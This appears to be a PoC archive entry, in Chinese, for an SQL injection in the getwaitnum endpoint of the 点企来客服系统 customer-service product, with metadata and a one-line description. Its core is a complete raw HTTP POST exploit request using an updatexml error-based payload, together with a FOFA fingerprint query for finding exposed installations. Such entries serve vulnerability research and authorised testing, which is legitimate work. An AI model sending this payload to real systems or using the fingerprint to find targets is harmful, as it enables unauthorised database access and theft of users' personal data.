---
title: 点企来客服系统getwaitnum存在sql注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 点企来客服系统
published: '2024-08-25'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8067.html
biupoc_url: https://poc.biu.life/ti/w7CVqGqGTjry3a9VSS2_qruu9OLVQ42zL6GRx2gN4t_Hh7wqwDWgST34WoMHI1gSiCi9GDW5SvKuJ8iUivbZ54mf6P4mzzhAWmhz58fz5Q
references: []
---

# 点企来客服系统getwaitnum存在sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/w7CVqGqGTjry3a9VSS2_qruu9OLVQ42zL6GRx2gN4t_Hh7wqwDWgST34WoMHI1gSiCi9GDW5SvKuJ8iUivbZ54mf6P4mzzhAWmhz58fz5Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：点企来客服系统
- **收录日期**：2024-08-25
- **PoC 状态**：Public

## 描述

点企来客服系统getwaitnum存在sql注入漏洞，攻击者未经授权可以访问数据库中的数据，盗取用户的隐私以及个人信息，造成用户的信息泄露。

## PoC

```http
# 点企来客服系统getwaitnum存在sql注入漏洞



点企来客服系统getwaitnum存在sql注入漏洞，攻击者未经授权可以访问数据库中的数据，盗取用户的隐私以及个人信息，造成用户的信息泄露。



## fofa



```yaml

body="layui-form-item" && body="/admin/login/check.html"

```



## poc



```java

POST /admin/event/getwaitnum HTTP/2

Host: 

User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15

Connection: keep-alive

Content-Length: 84

Content-Type: application/x-www-form-urlencoded

X-Requested-With: XMLHttpRequest

Accept-Encoding: gzip, deflate, br



business_id[]=exp&business_id[]=+and+updatexml(1,concat(0x7e,md5(0x5c)),1)&groupid=1

```



![image-20240823213038237](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202408232130305.png)







## 漏洞来源



- https://mp.weixin.qq.com/s/unbf6JO5U9OAqdVq8YFbuQ
```

独立文件：[`pocs/2024/2024_点企来客服系统getwaitnum存在sql注入漏洞.http`](../../pocs/2024/2024_点企来客服系统getwaitnum存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8067.html
- 无
